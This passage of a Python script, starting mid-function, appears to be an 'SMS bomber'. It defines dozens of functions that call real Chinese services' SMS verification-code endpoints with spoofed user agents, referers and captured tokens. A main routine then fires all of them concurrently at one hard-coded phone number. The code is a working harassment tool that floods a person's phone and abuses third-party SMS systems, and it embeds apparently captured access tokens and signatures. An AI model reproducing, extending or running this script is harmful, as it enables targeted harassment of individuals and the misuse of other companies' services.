    except:
        pass

def send_sms_59(phone):
    try:
        url = "https://www.xtjfcd.com/api/api-service/api/getCode"
        headers = {
            "Host": "www.xtjfcd.com",
            "Connection": "keep-alive",
            "authorization": "",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx9fb2b19202fa5717/38/page-frame.html"
        }
        data = "{\"phoneNo\":\"13800000000\",\"sellerNo\":\"xt\",\"type\":\"3\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_60(phone):
    try:
        url = f"https://erp.fjtantu.cn/api/sys/getSmsCode?phone={phone}"
        headers = {
            "Host": "erp.fjtantu.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json;charset=utf-8",
            "source": "7",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "cache-control": "no-cache",
            "accept-charset": "utf-8",
            "x-access-token": "",
            "Referer": "https://servicewechat.com/wx120464bb36389b2b/25/page-frame.html"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_61(phone):
    try:
        url = "https://api.yccsparking.com/yccstc-service-api/account/getPin"
        headers = {
            "Host": "api.yccsparking.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "accept": "application/json",
            "Referer": "https://servicewechat.com/wx8c0f477b635e9b93/87/page-frame.html"
        }
        data = "{\"mobilenum\":\"15915637098\",\"pinlength\":6,\"verify_key\":\"\",\"verify_code\":\"\",\"from\":\"3\",\"utoken\":\"\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_63(phone):
    try:
        url = "https://www.kyxtpt.com/auth/api/v1/login/sms-valid-code-send"
        headers = {
            "Host": "www.kyxtpt.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "6zubypya": "[object Undefined]",
            "devicetype": "WECHAT",
            "accept": "application/json",
            "Referer": "https://servicewechat.com/wx73fb48c3856b005d/39/page-frame.html"
        }
        data = "{\"loginId\":\"15915637092\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_64(phone):
    try:
        url = "https://xxdz.maiziedu.cn/api/v2/sms/sendRegCode"
        headers = {
            "Host": "xxdz.maiziedu.cn",
            "Connection": "keep-alive",
            "authorization": "Bearer",
            "charset": "utf-8",
            "x-app-platform": "mp-weixin",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "x-app-version": "2.0.16",
            "Referer": "https://servicewechat.com/wx7c2d51b59c4fc80c/164/page-frame.html"
        }
        data = "{\"mobile\":\"15915637092\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_65(phone):
    try:
        url = "https://tjcx-server.crcctjyy.cn/his/smsVerification/sendVerification"
        headers = {
            "Host": "tjcx-server.crcctjyy.cn",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wx7631fd8e4006598c/2/page-frame.html"
        }
        data = "{\"phoneNumber\":\"15915637092\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_66(phone):
    try:
        url = "https://qcty.crscl.com.cn/crscl-wlgl-app-api/crscl-wlgl-user/cust/custSendAuthCodeRegister"
        headers = {
            "Host": "qcty.crscl.com.cn",
            "Connection": "keep-alive",
            "authorization": "",
            "charset": "utf-8",
            "appsign": "1e6dcc704d2479fb758c8c1fda241a91",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "timestamp": get_current_timestamp(),
            "Referer": "https://servicewechat.com/wx2a68df8c778b639b/61/page-frame.html"
        }
        data = "{\"mobileNumber\":\"15915637098\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_68(phone):
    try:
        url = "https://www.ylt56.com/validate_code.do"
        headers = {
            "Host": "www.ylt56.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "accept": "application/json",
            "Referer": "https://servicewechat.com/wx8a7568b39073e374/86/page-frame.html"
        }
        data = "phone_num=13800000000"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_72(phone):
    try:
        url = f"https://rihapi.rwjiankang.com/mobile/getRegisterCode?mobile={phone}&thirdEnv=1&userFrom=1"
        headers = {
            "Host": "rihapi.rwjiankang.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "thirdenv": "1",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "access-token": "e5a7a15927934fc4b74dbda078b1e490",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "inlet": "ypqjswszx",
            "Referer": "https://servicewechat.com/wxefea52822f229877/2/page-frame.html"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_73(phone):
    try:
        url = f"https://dingdangyjh.com/mallapi/phone/code?type=1&phone={phone}"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_74(phone):
    try:
        url = "https://live-server.yinghecloud.com/api/v1/common/sendPhoneCode"
        headers = {
            "Host": "live-server.yinghecloud.com",
            "Connection": "keep-alive",
            "traceid": "qs41d9522062046b3cfd49e190ee61",
            "charset": "utf-8",
            "role": "10",
            "latitude": "",
            "User-Agent": generate_random_user_agent(),
            "platformid": "yjt",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "version": "1.2.01",
            "platform": "wx-mini",
            "network": "wifi",
            "share_id": "1",
            "authorization": "Bearer",
            "system": "Android 15",
            "model": "V2403A",
            "content-type": "application/json",
            "osversion": "15",
            "loginappid": "10020",
            "brand": "vivo",
            "osname": "android",
            "longitude": "",
            "Referer": "https://servicewechat.com/wx87852a2ac8a9a856/40/page-frame.html"
        }
        data = "{\"phone\":\"13800000000\",\"role\":10,\"type\":7,\"reset\":true}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_75(phone):
    try:
        url = "https://svip.bgjtsvip.com/api/send_code"
        headers = {
            "Host": "svip.bgjtsvip.com",
            "Connection": "keep-alive",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "merchant-id": "57",
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "store-id": "479",
            "token": "",
            "Referer": "https://servicewechat.com/wx7966dac6db63ed45/60/page-frame.html"
        }
        data = "{\"mobile\":\"13800000000\",\"scene\":2}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_77(phone):
    try:
        url = f"https://app.yae111.com/base/getLoginSms?phone={phone}"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_78(phone):
    try:
        url = f"https://api-salus.yaoud.cn/infra/register/getAuthCode/{phone}"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_80(phone):
    try:
        url = "https://srv-uzone.bcpmdata.com/message/send"
        headers = {
            "Host": "srv-uzone.bcpmdata.com",
            "Connection": "keep-alive",
            "bcpm-platform": "miniprogram",
            "charset": "utf-8",
            "app-id": "LkdJdgSm",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/json",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "platform": "mp-weixin",
            "Referer": "https://servicewechat.com/wx9b8ad01a7a6f82af/119/page-frame.html"
        }
        data = "{\"area_code\":\"86\",\"phone\":\"13800000012\"}"
        data = replace_phone_in_data(data, phone)
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_82(phone):
    try:
        url = f"https://gcxy8.com/cnexam/miniApi/appUser/officialAccounts/member/registerSendToMobile?phonenumber={phone}"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_83(phone):
    try:
        url = "https://api.medlive.cn/v2/user/register/user_open_mobile_code_applet.php"
        cookies = {
            "ymtinfo": "eyJ1aWQiOiIiLCJyZXNvdXJjZSI6Im1pbmlwcm9ncmFtIiwiYXBwX25hbWUyIjoiZHJ1Z19taW5pcHJvZ3JhbSIsImV4dF92ZXJzaW9uIjoiMiIsInVuaW9uaWQiOiIifQ==",
        }
        headers = {
            "Host": "api.medlive.cn",
            "Connection": "keep-alive",
            "authorization": "",
            "charset": "utf-8",
            "User-Agent": generate_random_user_agent(),
            "content-type": "application/x-www-form-urlencoded",
            "Accept-Encoding": "gzip,compress,br,deflate",
            "Referer": "https://servicewechat.com/wxee6b2a17a0ad2720/4/page-frame.html"
        }
        current_ts = str(int(time.time()))
        data = f"mobile={phone}&resource=applet&app_name=drug_applet&timestamp={current_ts}"
        requests.post(url, headers=headers, cookies=cookies, data=data, timeout=5)
    except:
        pass

def send_sms_84(phone):
    """重庆地铁短信接口"""
    try:
        url = "https://ycx.cqmetro.cn/bas/mc/v1/send-sms-code"
        headers = {
            "Host": "ycx.cqmetro.cn",
            "Content-Type": "application/json",
            "signature": "Jsz+LXqnwqX2bghxG7QmumvxMMYXtIu1E3/dgYE7qgLDdgggleV711ATvebklUEWzvppqpKTFxvK4v9uAKwaZQj+xNF4e8LCftuAh2iouphUyJqIz39JMRNS7PxvzfntiC9rh8POX84LLwvYjOzISEB2+eE1+N2+DBENnA3Pfys=",
            "Referer": "https://servicewechat.com/wxa17aea49c17829df/8/page-frame.html"
        }
        data = json.dumps({"mobile_phone": phone, "sms_type": "0"})
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_85(phone):
    """挂号hao短信接口"""
    try:
        url = "https://168api-tyxcx.zaiguahao.com/api/common/smsSend"
        headers = {
            "Host": "168api-tyxcx.zaiguahao.com",
            "Content-Type": "application/json",
            "openid": "oV6zA6w65irzV1-yy9fI-q2XoQfs"
        }
        data = json.dumps({"applets_id": 1352, "phone": phone})
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_87(phone):
    """快递zs短信接口"""
    try:
        url = "https://xcx.kuaidizs.cn/xcx/identity/sendCapcha"
        headers = {
            "Host": "xcx.kuaidizs.cn",
            "Content-Type": "application/json",
            "token": "2da74f341fa94690a8e7318ab8682605oV0yQ4o5tAp-Gkp9tMFJH8YWs1oE"
        }
        data = json.dumps({"phone": phone})
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_88(phone):
    """快递100短信接口"""
    try:
        url = "https://p.kuaidi100.com/xcx/sms/sendcode"
        headers = {
            "Host": "p.kuaidi100.com",
            "Content-Type": "application/x-www-form-urlencoded",
            "Referer": "https://servicewechat.com/wx1dd3d8b53b02d7cf/553/page-frame.html"
        }
        data = f"name={phone}&validcode="
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_90(phone):
    """101s短信接口"""
    try:
        url = "https://www.101s.com.cn/prod-api/memorial_hall/user/send"
        headers = {
            "Host": "www.101s.com.cn",
            "Content-Type": "application/json",
            "Referer": "https://servicewechat.com/wxff5c9882b5e61d35/9/page-frame.html"
        }
        data = json.dumps({"phone": phone})
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_93(phone):
    """xinhualeyu短信接口"""
    try:
        url = f"https://api.xinhualeyu.com/uums/account/sendSms?loginType=1&mobile={phone}&operaType=1"
        headers = {
            "User-Agent": generate_random_user_agent(),
            "Accept-Encoding": "gzip, deflate, br"
        }
        requests.get(url, headers=headers, timeout=5)
    except:
        pass

def send_sms_96(phone):
    """hosian短信接口"""
    try:
        # 随机设备类型
        sys_type = random.choice(['ios', 'android', 'windows'])
        if sys_type == 'ios':
            ua = "Mozilla/5.0 (iPhone; CPU iPhone OS 18_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148 Html5Plus/1.0 (Immersed/44) uni-app"
        elif sys_type == 'android':
            ua = "Mozilla/5.0 (Linux; Android 14; SM-G998B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36 Html5Plus/1.0 uni-app"
        else:
            ua = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Html5Plus/1.0 uni-app"
        
        url = "https://game.hosian.com/api/sms"
        headers = {
            "Host": "game.hosian.com",
            "Accept": "*/*",
            "Authorization": "",
            "clientId": "",
            "locale": "zh",
            "Accept-Language": "zh-CN,zh-Hans;q=0.9",
            "Accept-Encoding": "gzip, deflate, br",
            "Content-Type": "application/json",
            "tenantId": "0",
            "lang": "zh_CN",
            "Connection": "keep-alive",
            "sign": "267670e6d840493d6a252e44bc86805bb3a8aab0740c436a5e600c557f197fdb",
            "User-Agent": ua
        }
        data = json.dumps({"phone": phone})
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_98(phone):
    """企联物流验证"""
    try:
        url = "http://scm.qlx56.com/gateway/scm-basic/v1/msgRecord/sendAuthCode"
        headers = {
            "Host": "scm.qlx56.com",
            "Content-Type": "application/json; charset=UTF-8",
            "User-Agent": generate_random_user_agent()
        }
        data = json.dumps({"mobile": phone, "tenantCode": "60087", "openId": "oapZHs4qwfJJEXDIrFhnx62bPDiY"})
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_99(phone):
    """信安服务"""
    try:
        url = "https://passport.xag.cn/home/sms_code"
        headers = {
            "Host": "passport.xag.cn",
            "Content-Type": "application/x-www-form-urlencoded",
            "User-Agent": generate_random_user_agent()
        }
        data = f"icc=86&phone={phone}"
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_100(phone):
    """快仓物流"""
    try:
        url = "https://api.kucee.com/website.Access/getPhoneCode"
        headers = {
            "Host": "api.kucee.com",
            "Content-Type": "application/json",
            "User-Agent": generate_random_user_agent()
        }
        data = json.dumps({"phone": phone, "type": "1", "storeId": "0"})
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

def send_sms_102(phone):
    """中联服务"""
    try:
        url = "https://sso.zlgx.com/api/v2/sms/sendVerificationCode"
        headers = {
            "Host": "sso.zlgx.com",
            "Content-Type": "application/json; charset=utf-8",
            "User-Agent": generate_random_user_agent()
        }
        data = json.dumps({
            "params": {
                "phone": phone,
                "platfromCode": "fpop"
            }
        })
        requests.post(url, headers=headers, data=data, timeout=5)
    except:
        pass

# ---------- 将所有接口函数加入列表 ----------
sms_functions = [
    send_sms_2, send_sms_3, send_sms_4, send_sms_5, send_sms_6, send_sms_7, send_sms_8,
    send_sms_11, send_sms_12, send_sms_13, send_sms_14, send_sms_15,
    send_sms_17, send_sms_18, send_sms_19, send_sms_20,
    send_sms_22, send_sms_23, send_sms_24, send_sms_25, send_sms_26, send_sms_27, send_sms_28,
    send_sms_30, send_sms_32, send_sms_34, send_sms_35,
    send_sms_38, send_sms_39,
    send_sms_41, send_sms_42, send_sms_43, send_sms_44, send_sms_45, send_sms_46,
    send_sms_50, send_sms_51, send_sms_52, send_sms_53,
    send_sms_56, send_sms_57, send_sms_58, send_sms_59,
    send_sms_60, send_sms_61,
    send_sms_63, send_sms_64, send_sms_65, send_sms_66,
    send_sms_68,
    send_sms_72, send_sms_73, send_sms_74, send_sms_75,
    send_sms_77, send_sms_78,
    send_sms_80,
    send_sms_82, send_sms_83, send_sms_84, send_sms_85,
    send_sms_87, send_sms_88,
    send_sms_90,
    send_sms_93,
    send_sms_96,
    send_sms_98, send_sms_99, send_sms_100, send_sms_102
]

def send_wrapper(func, phone):
    """包装函数，捕获异常并返回成功状态"""
    try:
        func(phone)
        return True
    except Exception:
        return False

def main():
    phone = "18939929697"
    if not phone or not phone.isdigit() or len(phone) != 11:
        print("请输入有效的11位手机号码！")
        return

    total = len(sms_functions)
    print(f"共发现 {total} 个短信接口，开始并发发送（线程数5）...")
    success = 0
    fail = 0

    with ThreadPoolExecutor(max_workers=5) as executor:
        future_to_func = {executor.submit(send_wrapper, func, phone): func.__name__ for func in sms_functions}
        for future in as_completed(future_to_func):
            func_name = future_to_func[future]
            try:
                if future.result():
                    success += 1
                    print(f"[{func_name}] 发送成功 (成功: {success}, 失败: {fail})")
                else:
                    fail += 1
                    print(f"[{func_name}] 发送失败 (成功: {success}, 失败: {fail})")
            except Exception as e:
                fail += 1
                print(f"[{func_name}] 发送异常: {e} (成功: {success}, 失败: {fail})")

    print(f"成功: {success}, 失败: {fail}, 总计: {total}")

if __name__ == "__main__":
    main()
